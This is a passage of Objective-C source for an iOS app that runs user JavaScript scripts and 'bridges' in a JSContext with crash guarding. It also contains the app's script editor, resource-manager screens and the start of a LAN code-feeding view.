                 "  详情: crashGuardStatus() 或 GET /ping 的 guard 字段。",
                guardedSig, strsignal(guardedSig), RYGuardLastAddr(), RYGuardLastPrim()];
        if (onLine) onLine(what);
        double ms0 = ([[NSDate date] timeIntervalSince1970] - t0) * 1000.0;
        objcLiveHandleDrain();   // V2.4.33：崩溃兜底返回前也释放保活对象（防泄漏到下一轮 eval）
        if (onDone) onDone(nil, what, ms0);
        return;
    }

    JSContext *ctx = [[JSContext alloc] init];
    // Bug 3 修复：异常要带 name / message / stack 前 20 行，别只给一行 description
    ctx.exceptionHandler = ^(JSContext *c, JSValue *e) {
        NSString *m = rycExceptionText(e, @"JS");
        [errs addObject:m];
        if (onLine) onLine(m);
    };
    ctx[@"print"] = ^(id arg) {
        NSMutableArray *parts = [NSMutableArray array];
        if ([arg isKindOfClass:[NSArray class]]) { for (id a in arg) [parts addObject:[a description]]; }
        else if (arg != nil && ![arg isEqual:[NSNull null]]) { [parts addObject:[arg description]]; }
        if (onLine) onLine([parts componentsJoinedByString:@" "]);
    };
    [ctx evaluateScript:@"var console={log:function(){print.apply(null,arguments);},error:function(){print.apply(null,arguments);},info:function(){print.apply(null,arguments);},warn:function(){print.apply(null,arguments);}};"];
    installPrimitives(ctx);
    loadBridgeFiles(ctx);
    NSString *eng = loadEngineSource();
    if (eng && [eng length]) [ctx evaluateScript:eng];

    NSString *resStr = nil;
    NSString *err = nil;
    @try {
        JSValue *runFn = ctx[@"RYC_RUN"];
        JSValue *res = nil;
        if (runFn && ![runFn isUndefined]) res = [runFn callWithArguments:@[code ? code : @""]];
        else res = [ctx evaluateScript:(code ? code : @"")];
        if (res && ![res isUndefined] && ![res isNull]) resStr = [res description];
    } @catch (NSException *e) {
        err = [NSString stringWithFormat:@"%@: %@", e.name, e.reason];
    }
    if (ctx.exception && ctx.exception != nil) err = rycExceptionText(ctx.exception, @"JS");
    if (err == nil && errs.count > 0) err = [errs componentsJoinedByString:@"\n"];

    double ms = ([[NSDate date] timeIntervalSince1970] - t0) * 1000.0;
    RY_GUARD_DISARM();   // 正常跑完：撤掉检查点（撤了之后崩溃就恢复"真崩"老行为）
    objcLiveHandleDrain();   // V2.4.33：eval 正常结束 → 释放本轮所有保活对象
    [[RYPermLog shared] endScriptScope];   // V2.4.6 作用域随脚本结束
    if (onDone) onDone(resStr, err, ms);
}

// ---- Autorun 用：同步执行并汇总成 JSON（复用上面的流式执行器）----
static NSString *RYAutorunRunCapture(NSString *code) {
    NSMutableArray *cap = [NSMutableArray array];
    __block NSString *resStr = nil;
    __block NSString *err = nil;
    __block double ms = 0;
    int seqBefore = RYGuardSeq();          // 用来判断"本次执行有没有被崩溃兜底拦下"
    RYExecStream(code,
                 ^(NSString *line) { if (line) [cap addObject:line]; },
                 ^(NSString *r, NSString *e, double m) { resStr = r; err = e; ms = m; });

    NSString *out = [cap componentsJoinedByString:@"\n"];
    NSMutableDictionary *d = [@{
        @"ok":     (err ? @NO : @YES),
        @"output": (out ? out : @""),
        @"result": (resStr ? resStr : [NSNull null]),
        @"error":  (err ? err : [NSNull null]),
        @"ms":     @((int)ms)
    } mutableCopy];
    // ★ 崩溃兜底标注：调用方（AI）可以直接按 guarded 分流 ——
    //   guarded=true ⇒ 这条代码会把这个 App 打崩，但已被拦下，进程还活着；
    //   结论仍然是"会崩"，别当成普通失败重试。
    if (RYGuardSeq() != seqBefore) {
        d[@"guarded"]     = @YES;
        d[@"guardSignal"] = @(RYGuardLastSignal());
        d[@"guardAddr"]   = [NSString stringWithFormat:@"0x%llx", RYGuardLastAddr()];
        d[@"guardPrim"]   = [NSString stringWithUTF8String:RYGuardLastPrim()];
    } else {
        d[@"guarded"] = @NO;
    }
    NSData *jd = [NSJSONSerialization dataWithJSONObject:d options:0 error:NULL];
    NSString *s = jd ? [[NSString alloc] initWithData:jd encoding:NSUTF8StringEncoding] : nil;
    return s ? s : @"{\"ok\":false,\"error\":\"serialize failed\"}";
}

// ============================================================
//  UI — 受保护外壳（资源管理器 / 脚本 / 桥）
//  注意：本段为 UI 加载逻辑，锁死在此文件。可编辑的「底层」JS（engine.js + bridge_*.js）
//       一律运行时从 Documents 读取（无效则回落 bundle），碰不到这里的原生代码。
// ============================================================
@implementation OutputVC
- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = [UIColor systemBackgroundColor];
    self.title = @"输出";
    self.navigationItem.leftBarButtonItem = [[UIBarButtonItem alloc] initWithTitle:@"返回" style:UIBarButtonItemStylePlain target:self action:@selector(goBack)];
    _textView = [[UITextView alloc] initWithFrame:self.view.bounds];
    _textView.autoresizingMask = UIViewAutoresizingFlexibleWidth | UIViewAutoresizingFlexibleHeight;
    _textView.editable = NO;
    _textView.font = [UIFont fontWithName:@"Menlo" size:11] ?: [UIFont systemFontOfSize:11];
    [self.view addSubview:_textView];
    if (gOutBuf && gOutBuf.length) _textView.text = [gOutBuf copy];
    gOutTV = _textView;
}
- (void)viewWillDisappear:(BOOL)animated { [super viewWillDisappear:animated]; if (gOutTV == _textView) gOutTV = nil; }
// 返回：有上级页面就 pop（经典控制台 push 进来的）；模态弹出的（资源管理器那条路）就 dismiss
- (void)goBack {
    if (self.navigationController && self.navigationController.viewControllers.count > 1) {
        [self.navigationController popViewControllerAnimated:YES];
    } else if (self.presentingViewController) {
        [self dismissViewControllerAnimated:YES completion:nil];
    }
}
@end

// ---- 编辑器（新增/编辑 脚本·桥）----
@class EditorVC;
@interface EditorVC : UIViewController
@property (nonatomic, weak) UIViewController *hostVC;
@property (nonatomic, strong) UITextField *nameField;
@property (nonatomic, strong) UITextView *codeView;
@property (nonatomic, assign) BOOL isBridge;
@property (nonatomic, assign) BOOL isEdit;
@property (nonatomic, strong) NSString *origName;
@end
@implementation EditorVC
- (void)viewDidLoad {
    [super viewDidLoad];
    self.view.backgroundColor = [UIColor systemBackgroundColor];
    self.title = _isBridge ? (_isEdit ? @"编辑桥" : @"安装桥") : (_isEdit ? @"编辑脚本" : @"添加脚本");
    self.navigationItem.rightBarButtonItem = [[UIBarButtonItem alloc] initWithTitle:@"保存" style:UIBarButtonItemStyleDone target:self action:@selector(onSave)];
    self.navigationItem.leftBarButtonItem = [[UIBarButtonItem alloc] initWithTitle:@"取消" style:UIBarButtonItemStylePlain target:self action:@selector(onCancel)];
    _nameField = [[UITextField alloc] init]; _nameField.translatesAutoresizingMaskIntoConstraints = NO;
    _nameField.borderStyle = UITextBorderStyleRoundedRect; _nameField.font = [UIFont systemFontOfSize:14];
    _nameField.placeholder = _isBridge ? @"桥名，如 mytool（自动加 bridge_ 前缀）" : @"脚本名，如 my_probe.js";
    [self.view addSubview:_nameField];
    _codeView = [[UITextView alloc] init]; _codeView.translatesAutoresizingMaskIntoConstraints = NO;
    _codeView.font = [UIFont fontWithName:@"Menlo" size:12] ?: [UIFont systemFontOfSize:12];
    _codeView.layer.borderColor = [UIColor secondaryLabelColor].CGColor; _codeView.layer.borderWidth = 1.0; _codeView.layer.cornerRadius = 8;
    [self.view addSubview:_codeView];
    if (_isEdit && _origName) { _nameField.text = _origName; _nameField.enabled = NO; _codeView.text = loadScriptByName(_origName) ?: @""; }
    else if (_isBridge) { _codeView.text = @"// 桥：定义高层函数，下次执行代码时自动可用\nfunction myBridgeHello() { return \"hello from my bridge\"; }\n"; }
    else { _codeView.text = @"// 粘贴 JS 探针，保存后进「资源管理器→脚本」即可运行\nprint(\"hello from my script\");\n"; }
    [NSLayoutConstraint activateConstraints:@[
        [_nameField.topAnchor constraintEqualToAnchor:self.view.safeAreaLayoutGuide.topAnchor constant:12],
        [_nameField.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor constant:12],
        [_nameField.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor constant:-12],
        [_codeView.topAnchor constraintEqualToAnchor:_nameField.bottomAnchor constant:12],
        [_codeView.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor constant:12],
        [_codeView.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor constant:-12],
        [_codeView.bottomAnchor constraintEqualToAnchor:self.view.safeAreaLayoutGuide.bottomAnchor constant:-12],
    ]];
}
- (void)onSave {
    NSString *raw = _nameField.text ?: @""; NSString *name = [raw stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceAndNewlineCharacterSet]];
    if (name.length == 0) { [self alert:@"请先填名字"]; return; }
    if (_isBridge && ![name hasPrefix:@"bridge_"]) name = [@"bridge_" stringByAppendingString:name];
    NSString *r = saveScriptToDocs(name, _codeView.text ?: @"");
    if ([r hasPrefix:@"[saveScript"]) { [self alert:r]; return; }
    [self dismissViewControllerAnimated:YES completion:^{ if ([_hostVC respondsToSelector:@selector(refreshRM)]) [_hostVC performSelector:@selector(refreshRM)]; }];
}
- (void)onCancel { [self dismissViewControllerAnimated:YES completion:nil]; }
- (void)alert:(NSString*)msg { UIAlertController *a = [UIAlertController alertControllerWithTitle:@"提示" message:msg preferredStyle:UIAlertControllerStyleAlert]; [a addAction:[UIAlertAction actionWithTitle:@"好" style:UIAlertActionStyleDefault handler:nil]]; [self presentViewController:a animated:YES completion:nil]; }
@end

// ---- 资源管理器（2 分类：脚本 / 桥；修补模块已于 V2.2 移除）----
//  同一份实现支持两种呈现：
//   · embedded = YES → 外壳的第 4 个面板，**内嵌整页显示**（深色现代样式，无导航栏）
//   · embedded = NO  → 「设置 → 经典界面」里的旧入口，**模态弹出**（保留导航栏 + 关闭按钮）
//  配色对齐外壳（MainShell 的 RY_* 宏），那套是文件内宏，这里复制一份 RM_* 保持视觉一致。
#define RM_BG      [UIColor colorWithRed:0.051f green:0.067f blue:0.090f alpha:1.0f]  // #0d1117
#define RM_PANEL   [UIColor colorWithRed:0.086f green:0.106f blue:0.133f alpha:1.0f]  // #161b22
#define RM_BORDER  [UIColor colorWithRed:0.188f green:0.212f blue:0.239f alpha:1.0f]  // #30363d
#define RM_TEXT    [UIColor colorWithRed:0.788f green:0.820f blue:0.851f alpha:1.0f]  // #c9d1d9
#define RM_MUTED   [UIColor colorWithRed:0.545f green:0.580f blue:0.620f alpha:1.0f]  // #8b949e
#define RM_ACCENT  [UIColor colorWithRed:0.184f green:0.506f blue:0.969f alpha:1.0f]  // #2f81f7

@class ResourceManagerVC;
@interface ResourceManagerVC : UIViewController <UITableViewDelegate, UITableViewDataSource, UIDocumentPickerDelegate>
@property (nonatomic, strong) UISegmentedControl *seg;
@property (nonatomic, strong) UITableView *table;
@property (nonatomic, strong) UILabel *hintLabel;
@property (nonatomic, strong) UIButton *addBtn;
@property (nonatomic, strong) NSArray *scripts;
@property (nonatomic, strong) NSArray *bridges;
@property (nonatomic, strong) NSArray *packs;      // V2.6.0 资源包列表
@property (nonatomic, assign) BOOL lpAdded;
@property (nonatomic, assign) BOOL embedded;      // YES = 外壳内嵌面板
@property (nonatomic, strong) UISegmentedControl *appFilterSeg;  // V2.6.9：App 段 全部/适用
@property (nonatomic, strong) NSLayoutConstraint *appFilterHeight;
@end
@implementation ResourceManagerVC
- (void)viewDidLoad {
    [super viewDidLoad];
    BOOL emb = self.embedded;
    self.view.backgroundColor = emb ? RM_BG : [UIColor systemBackgroundColor];
    self.title = @"资源管理器";
    if (!emb) {
        // 模态弹出（经典界面入口）才需要"关闭"；内嵌面板由外壳的导航项切换
        self.navigationItem.leftBarButtonItem = [[UIBarButtonItem alloc] initWithTitle:@"关闭"
                                                                                style:UIBarButtonItemStylePlain
                                                                               target:self action:@selector(close)];
    }
    CGFloat pad = emb ? 16.0f : 12.0f;

    _seg = [[UISegmentedControl alloc] initWithItems:@[@"脚本", @"桥", @"资源包", @"App"]];
    _seg.translatesAutoresizingMaskIntoConstraints = NO; _seg.selectedSegmentIndex = 0;
    [_seg addTarget:self action:@selector(segChanged) forControlEvents:UIControlEventValueChanged];
    if (emb) {                                  // 深色现代样式，跟外壳同一套配色
        _seg.selectedSegmentTintColor = RM_ACCENT;
        _seg.backgroundColor = RM_PANEL;
        [_seg setTitleTextAttributes:@{NSForegroundColorAttributeName: RM_TEXT} forState:UIControlStateNormal];
        [_seg setTitleTextAttributes:@{NSForegroundColorAttributeName: [UIColor whiteColor]} forState:UIControlStateSelected];
    }
    [self.view addSubview:_seg];

    // 「新建」按钮做成面板内的圆形/圆角按钮（不再依赖导航栏 rightBarButtonItem，
    // 因为内嵌模式下没有导航栏 —— 这正是上一版加不了东西的原因）
    _addBtn = [UIButton buttonWithType:UIButtonTypeSystem];
    _addBtn.translatesAutoresizingMaskIntoConstraints = NO;
    [_addBtn setImage:[UIImage systemImageNamed:@"plus"] forState:UIControlStateNormal];
    _addBtn.tintColor = emb ? RM_ACCENT : [UIColor systemBlueColor];
    _addBtn.backgroundColor = emb ? RM_PANEL : [UIColor secondarySystemBackgroundColor];
    _addBtn.layer.cornerRadius = 8.0f;
    _addBtn.layer.borderWidth = 0.5f;
    _addBtn.layer.borderColor = (emb ? RM_BORDER : [UIColor separatorColor]).CGColor;
    [_addBtn addTarget:self action:@selector(addCurrent) forControlEvents:UIControlEventTouchUpInside];
    [self.view addSubview:_addBtn];

    _hintLabel = [[UILabel alloc] init];
    _hintLabel.translatesAutoresizingMaskIntoConstraints = NO;
    _hintLabel.font = [UIFont systemFontOfSize:11.0f];
    _hintLabel.textColor = emb ? RM_MUTED : [UIColor secondaryLabelColor];
    _hintLabel.text = @"脚本: 运行 · 桥: 开关 · 资源包: 详情 · App: 点击打开 · + 仅脚本/桥/资源包可用";
    [self.view addSubview:_hintLabel];

    // 内嵌模式用 insetGrouped：圆角卡片行，现代观感；模态模式保持原来的 plain
    _table = [[UITableView alloc] initWithFrame:CGRectZero
                                          style:(emb ? UITableViewStyleInsetGrouped : UITableViewStylePlain)];
    _table.translatesAutoresizingMaskIntoConstraints = NO;
    _table.delegate = self; _table.dataSource = self;
    if (emb) {
        _table.backgroundColor = RM_BG;
        _table.indicatorStyle = UIScrollViewIndicatorStyleWhite;
    }
    [self.view addSubview:_table];
    // V2.6.9：App 段二级选项卡（全部 App / 适用的 App）——默认隐藏
    _appFilterSeg = [[UISegmentedControl alloc] initWithItems:@[@"全部 App", @"适用的 App"]];
    _appFilterSeg.translatesAutoresizingMaskIntoConstraints = NO;
    _appFilterSeg.selectedSegmentIndex = 0;
    _appFilterSeg.hidden = YES;
    if (emb) { _appFilterSeg.selectedSegmentTintColor = RM_ACCENT; _appFilterSeg.backgroundColor = RM_PANEL; }
    [_appFilterSeg addTarget:self action:@selector(appFilterChanged) forControlEvents:UIControlEventValueChanged];
    [self.view addSubview:_appFilterSeg];
    _lpAdded = NO;

    [NSLayoutConstraint activateConstraints:@[
        [_seg.topAnchor constraintEqualToAnchor:self.view.safeAreaLayoutGuide.topAnchor constant:10],
        [_seg.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor constant:pad],
        [_addBtn.leadingAnchor constraintEqualToAnchor:_seg.trailingAnchor constant:8],
        [_addBtn.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor constant:-pad],
        [_addBtn.centerYAnchor constraintEqualToAnchor:_seg.centerYAnchor],
        [_addBtn.widthAnchor constraintEqualToConstant:40],
        [_addBtn.heightAnchor constraintEqualToConstant:32],
        [_appFilterSeg.topAnchor constraintEqualToAnchor:_seg.bottomAnchor constant:8],
        [_appFilterSeg.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor constant:pad],
        [_appFilterSeg.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor constant:-pad],
        [_hintLabel.topAnchor constraintEqualToAnchor:_appFilterSeg.bottomAnchor constant:8],
        [_hintLabel.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor constant:pad + 2],
        [_hintLabel.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor constant:-(pad + 2)],
        [_table.topAnchor constraintEqualToAnchor:_hintLabel.bottomAnchor constant:4],
        [_table.leadingAnchor constraintEqualToAnchor:self.view.leadingAnchor constant:0],
        [_table.trailingAnchor constraintEqualToAnchor:self.view.trailingAnchor constant:0],
        [_table.bottomAnchor constraintEqualToAnchor:self.view.safeAreaLayoutGuide.bottomAnchor constant:0],
    ]];
    self.appFilterHeight = [_appFilterSeg.heightAnchor constraintEqualToConstant:32];
    self.appFilterHeight.active = YES;
    [self refreshRM];
    [[NSNotificationCenter defaultCenter] addObserver:self selector:@selector(onRunScriptNote:) name:@"RYRunScriptSource" object:nil];
    [[NSNotificationCenter defaultCenter] addObserver:self selector:@selector(refreshRM) name:@"RYPacksChangedNotification" object:nil];
}
- (void)onRunScriptNote:(NSNotification *)note { RunCode(self, note.object); }
- (void)refreshRM {
    NSString *dd = docsDir();
    NSArray *df = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:dd error:nil] ?: @[];
    NSMutableArray *sc = [NSMutableArray array];
    for (NSString *f in df) { if ([[f pathExtension] isEqualToString:@"js"] && ![f hasPrefix:@"bridge_"] && ![f isEqualToString:@"engine.js"]) [sc addObject:f]; }
    _scripts = sc;
    NSMutableArray *br = [NSMutableArray array]; NSMutableSet *seen = [NSMutableSet set];
    NSArray *docsB = [df filteredArrayUsingPredicate:[NSPredicate predicateWithFormat:@"SELF BEGINSWITH 'bridge_' AND SELF ENDSWITH '.js'"]];
    for (NSString *f in docsB) { [br addObject:f]; [seen addObject:f]; }
    // V2.6.1：取消内置桥概念——桥段只显示资源包管理的桥（由资源包面板查看）
    (void)seen;
    _bridges = br;
    _packs = [[RYResourcePackManager shared] allPacks];   // V2.6.0
    [_table reloadData];
}
- (void)segChanged {
    BOOL isApp = (_seg.selectedSegmentIndex == 3);
    _appFilterSeg.hidden = !isApp;
    self.appFilterHeight.constant = isApp ? 32 : 0;
    [self refreshRM];
    _addBtn.hidden = isApp;
}
- (void)appFilterChanged { [self refreshRM]; }
- (NSArray<RYAppInfo *> *)currentAppList {
    return (_appFilterSeg.selectedSegmentIndex == 1) ? [[RYMetricApp shared] applicableApps] : [[RYMetricApp shared] allApps];
}
- (void)addCurrent {
    if (_seg.selectedSegmentIndex == 0) { EditorVC *e = [[EditorVC alloc] init]; e.hostVC = self; e.isBridge = NO; e.isEdit = NO;
        UINavigationController *nav = [[UINavigationController alloc] initWithRootViewController:e]; nav.modalPresentationStyle = UIModalPresentationFormSheet; [self presentViewController:nav animated:YES completion:nil]; }
    else if (_seg.selectedSegmentIndex == 1) { EditorVC *e = [[EditorVC alloc] init]; e.hostVC = self; e.isBridge = YES; e.isEdit = NO;
        UINavigationController *nav = [[UINavigationController alloc] initWithRootViewController:e]; nav.modalPresentationStyle = UIModalPresentationFormSheet; [self presentViewController:nav animated:YES completion:nil]; }
    else if (_seg.selectedSegmentIndex == 2) {   // V2.6.1：添加资源包（官方源 / 导入.rct）
        __weak typeof(self) ws = self;
        RYPresentAddPackPicker(self, ^{
            UIDocumentPickerViewController *picker = [[UIDocumentPickerViewController alloc]
                initForOpeningContentTypes:@[[UTType typeWithIdentifier:@"public.archive"] ?: [UTType typeWithIdentifier:@"public.data"]]
                asCopy:YES];
            picker.delegate = ws;
            picker.allowsMultipleSelection = NO;
            picker.modalPresentationStyle = UIModalPresentationFormSheet;
            [ws presentViewController:picker animated:YES completion:nil];
        });
        return;
    }
    else if (_seg.selectedSegmentIndex == 3) {   // V2.6.8：App 段不可用 + 号
        [self alert:@"App 段不支持添加：内置 App 固定，切「全部 App / 适用的 App」查看"];
    }
}
// V2.6.0：资源包导入回调
- (void)documentPicker:(UIDocumentPickerViewController *)controller didPickDocumentsAtURLs:(NSArray<NSURL *> *)urls {
    if (urls.count == 0) return;
    NSDictionary *r = [[RYResourcePackManager shared] importRCT:urls[0]];
    NSString *msg = [r[@"ok"] boolValue]
        ? [NSString stringWithFormat:@"✅ 已导入资源包「%@」\n标识: %@", r[@"name"], r[@"key"]]
        : [NSString stringWithFormat:@"❌ 导入失败\n%@", r[@"error"] ?: @"未知错误"];
    [self alert:msg];
    [self refreshRM];
}

- (NSInteger)tableView:(UITableView *)tv numberOfRowsInSection:(NSInteger)s {
    if (_seg.selectedSegmentIndex == 0) return _scripts.count;
    if (_seg.selectedSegmentIndex == 1) return _bridges.count;
    if (_seg.selectedSegmentIndex == 2) return _packs.count;   // V2.6.0 资源包段
    return [self currentAppList].count;   // V2.6.9：数据驱动
}
- (UITableViewCell *)tableView:(UITableView *)tv cellForRowAtIndexPath:(NSIndexPath *)ip {
    UITableViewCell *c = [tv dequeueReusableCellWithIdentifier:@"c"] ?: [[UITableViewCell alloc] initWithStyle:UITableViewCellStyleSubtitle reuseIdentifier:@"c"];
    if (self.embedded) {                     // 深色卡片行（配色对齐外壳）
        c.backgroundColor = RM_PANEL;
        c.textLabel.textColor = RM_TEXT;
        c.detailTextLabel.textColor = RM_MUTED;
        UIView *sel = [[UIView alloc] init];
        sel.backgroundColor = [UIColor colorWithWhite:1.0f alpha:0.06f];
        c.selectedBackgroundView = sel;
    }
    if (_seg.selectedSegmentIndex == 0) { NSString *n = _scripts[ip.row]; c.textLabel.text = n; c.detailTextLabel.text = @"脚本（点击运行）"; c.accessoryType = UITableViewCellAccessoryNone; c.accessoryView = nil; }
    else if (_seg.selectedSegmentIndex == 1) { NSString *n = _bridges[ip.row]; c.textLabel.text = n; BOOL en = bridgeIsEnabled(n);
        BOOL isOverride = [[NSFileManager defaultManager] fileExistsAtPath:[docsDir() stringByAppendingPathComponent:n]] && [bundledScripts() containsObject:n];
        NSString *detail = en ? @"已开启" : @"已关闭";
        if (isOverride) detail = [detail stringByAppendingString:@" · 覆盖版(还原=删覆盖回落原版)"];
        c.detailTextLabel.text = detail;
        UISwitch *sw = [[UISwitch alloc] init]; sw.on = en; sw.tag = ip.row;
        if (self.embedded) sw.onTintColor = RM_ACCENT;
        [sw addTarget:self action:@selector(toggleBridge:) forControlEvents:UIControlEventValueChanged]; c.accessoryView = sw; }
    else if (_seg.selectedSegmentIndex == 2) {   // V2.6.0 资源包
        RYResourcePackInfo *p = _packs[ip.row];
        c.textLabel.text = p.name;
        NSString *status = p.enabled ? @"已启用" : @"已禁用";
        NSString *detail = [NSString stringWithFormat:@"%@ · %@ · %lu 桥 / %lu 脚本",
                            status, p.version ?: @"?", (unsigned long)p.bridges.count, (unsigned long)p.scripts.count];
        if (p.builtin) detail = [detail stringByAppendingString:@" · 内置"];
        c.detailTextLabel.text = detail;
        c.accessoryType = UITableViewCellAccessoryDisclosureIndicator;
        c.accessoryView = nil;
    }
    else if (_seg.selectedSegmentIndex == 3) {   // V2.6.9：App（数据驱动）
        RYAppInfo *ai = [self currentAppList][ip.row];
        c.textLabel.text = ai.name;
        c.detailTextLabel.text = ai.detail;
        c.accessoryType = UITableViewCellAccessoryDisclosureIndicator;
        c.accessoryView = nil;
    }
    return c;
}
- (void)tableView:(UITableView *)tv didSelectRowAtIndexPath:(NSIndexPath *)ip {
    [tv deselectRowAtIndexPath:ip animated:YES];
    if (_seg.selectedSegmentIndex == 0) RunCode(self, loadScriptByName(_scripts[ip.row]));
    else if (_seg.selectedSegmentIndex == 2) {   // V2.6.1：资源包详情面板
        RYResourcePackInfo *p = _packs[ip.row];
        RYResourcePackDetailVC *d = [RYResourcePackDetailVC new];
        d.packKey = p.key;
        UINavigationController *nav = [[UINavigationController alloc] initWithRootViewController:d];
        nav.modalPresentationStyle = UIModalPresentationPageSheet;   // 浮窗，不是整页
        [self presentViewController:nav animated:YES completion:nil];
    }
    else if (_seg.selectedSegmentIndex == 3) {   // V2.6.9：打开 App（后台则恢复）
        RYAppInfo *ai = [self currentAppList][ip.row];
        NSString *err = [[RYMetricApp shared] openApp:ai.key from:self];
        if (err) [self alert:[NSString stringWithFormat:@"打不开 %@\n%@", ai.name, err]];
    }
}
- (void)toggleBridge:(UISwitch *)sw {
    if (_seg.selectedSegmentIndex != 1) return;
    NSString *n = _bridges[sw.tag]; setBridgeEnabled(n, sw.on);
    [_table reloadRowsAtIndexPaths:@[[NSIndexPath indexPathForRow:sw.tag inSection:0]] withRowAnimation:UITableViewRowAnimationNone];
}
- (void)viewWillAppear:(BOOL)animated { [super viewWillAppear:animated]; [self refreshRM]; }
- (void)viewDidAppear:(BOOL)animated { [super viewDidAppear:animated]; if (!_lpAdded) { UILongPressGestureRecognizer *lp = [[UILongPressGestureRecognizer alloc] initWithTarget:self action:@selector(onLongPress:)]; lp.minimumPressDuration = 0.5; [_table addGestureRecognizer:lp]; _lpAdded = YES; } }
- (void)onLongPress:(UILongPressGestureRecognizer *)g {
    if (g.state != UIGestureRecognizerStateBegan) return;
    CGPoint p = [g locationInView:_table]; NSIndexPath *ip = [_table indexPathForRowAtPoint:p]; if (!ip) return;
    if (_seg.selectedSegmentIndex == 0) {
        NSString *n = _scripts[ip.row];
        BOOL isUser = [[NSFileManager defaultManager] fileExistsAtPath:[docsDir() stringByAppendingPathComponent:n]];
        UIAlertController *a = [UIAlertController alertControllerWithTitle:n message:isUser ? @"用户脚本" : @"内置脚本（编辑=生成覆盖版；不可删内置）" preferredStyle:UIAlertControllerStyleActionSheet];
        [a addAction:[UIAlertAction actionWithTitle:@"运行" style:UIAlertActionStyleDefault handler:^(UIAlertAction *_) { RunCode(self, loadScriptByName(n)); }]];
        [a addAction:[UIAlertAction actionWithTitle:@"编辑" style:UIAlertActionStyleDefault handler:^(UIAlertAction *_) { EditorVC *e = [[EditorVC alloc] init]; e.hostVC = self; e.isBridge = NO; e.isEdit = YES; e.origName = n; UINavigationController *nav = [[UINavigationController alloc] initWithRootViewController:e]; nav.modalPresentationStyle = UIModalPresentationFormSheet; [self presentViewController:nav animated:YES completion:nil]; }]];
        if (isUser) [a addAction:[UIAlertAction actionWithTitle:@"删除" style:UIAlertActionStyleDestructive handler:^(UIAlertAction *_) { deleteDocScript(n); [self refreshRM]; }]];
        [a addAction:[UIAlertAction actionWithTitle:@"取消" style:UIAlertActionStyleCancel handler:nil]];
        if (UI_USER_INTERFACE_IDIOM() == UIUserInterfaceIdiomPad) { a.popoverPresentationController.sourceView = _table; a.popoverPresentationController.sourceRect = CGRectMake(p.x, p.y, 1, 1); }
        [self presentViewController:a animated:YES completion:nil];
    } else if (_seg.selectedSegmentIndex == 1) {
        NSString *n = _bridges[ip.row];
        BOOL isUser = [[NSFileManager defaultManager] fileExistsAtPath:[docsDir() stringByAppendingPathComponent:n]];
        BOOL isBundled = [bundledScripts() containsObject:n];
        NSString *msg;
        if (isUser && isBundled) msg = @"内置桥覆盖版（「还原」= 删覆盖、回落 bundle 原版）";
        else if (isUser) msg = @"用户桥（「删除」= 永久移除文件）";
        else msg = @"内置桥（「禁用」= 仅关闭；恢复初始底层走语法修复）";
        UIAlertController *a = [UIAlertController alertControllerWithTitle:n message:msg preferredStyle:UIAlertControllerStyleActionSheet];
        [a addAction:[UIAlertAction actionWithTitle:@"编辑" style:UIAlertActionStyleDefault handler:^(UIAlertAction *_) { EditorVC *e = [[EditorVC alloc] init]; e.hostVC = self; e.isBridge = YES; e.isEdit = YES; e.origName = n; UINavigationController *nav = [[UINavigationController alloc] initWithRootViewController:e]; nav.modalPresentationStyle = UIModalPresentationFormSheet; [self presentViewController:nav animated:YES completion:nil]; }]];
        if (isUser && isBundled)
            [a addAction:[UIAlertAction actionWithTitle:@"还原" style:UIAlertActionStyleDestructive handler:^(UIAlertAction *_) { deleteDocScript(n); [self refreshRM]; }]];
        else if (isUser)
            [a addAction:[UIAlertAction actionWithTitle:@"删除" style:UIAlertActionStyleDestructive handler:^(UIAlertAction *_) { deleteDocScript(n); [self refreshRM]; }]];
        else
            [a addAction:[UIAlertAction actionWithTitle:@"禁用" style:UIAlertActionStyleDestructive handler:^(UIAlertAction *_) { setBridgeEnabled(n, NO); [self refreshRM]; }]];
        [a addAction:[UIAlertAction actionWithTitle:@"取消" style:UIAlertActionStyleCancel handler:nil]];
        if (UI_USER_INTERFACE_IDIOM() == UIUserInterfaceIdiomPad) { a.popoverPresentationController.sourceView = _table; a.popoverPresentationController.sourceRect = CGRectMake(p.x, p.y, 1, 1); }
        [self presentViewController:a animated:YES completion:nil];
    } else if (_seg.selectedSegmentIndex == 2) {
        // V2.6.1：资源包操作统一走点击详情面板
    }
}
// 修补模块已移除（V2.2）：引擎/桥逻辑统一走 require() 动态加载，改底层不再需要内置编辑器。
- (void)alert:(NSString*)msg { UIAlertController *a = [UIAlertController alertControllerWithTitle:nil message:msg preferredStyle:UIAlertControllerStyleAlert]; [a addAction:[UIAlertAction actionWithTitle:@"好" style:UIAlertActionStyleDefault handler:nil]]; [self presentViewController:a animated:YES completion:nil]; }
@end

// 资源管理器工厂：外壳（MainShell）通过它拿本 VC，不必看到 main.m 内部的 @interface。
// RYMakeResourceManagerVC  = 模态弹出用（经典界面入口，带导航栏 + 关闭）
// RYMakeResourceManagerPane = 外壳内嵌面板用（现代深色样式，整页显示，不是弹窗）
UIViewController *RYMakeResourceManagerVC(void) {
    return [[ResourceManagerVC alloc] init];
}
UIViewController *RYMakeResourceManagerPane(void) {
    ResourceManagerVC *r = [[ResourceManagerVC alloc] init];
    r.embedded = YES;
    return r;
}
void RYResourceManagerRefresh(UIViewController *vc) {
    if ([vc isKindOfClass:[ResourceManagerVC class]]) [(ResourceManagerVC *)vc refreshRM];
}

// ---- LocalSend（局域网服务端投喂：Update / Code / UpdateIPA 三 head）----
@interface LocalSendDetailVC : UIViewController <NSURLSessionDelegate>
@property (nonatomic, strong) NSDictionary *payload;
@property (nonatomic, strong) UITextView *logView;
@property (nonatomic, strong) UITextView *codeView;
@end
@interface LocalSendVC : UIViewController <NSURLSessionDelegate>
@property (nonatomic, strong) UITextField *addrField;
@property (nonatomic, strong) NSURLSession *lsSession;
@property (nonatomic, strong) NSMutableData *lsData;
@property (nonatomic, copy) void (^lsCompletion)(NSData *data, NSURLResponse *resp, NSError *err);
@end
@implementation LocalSendVC
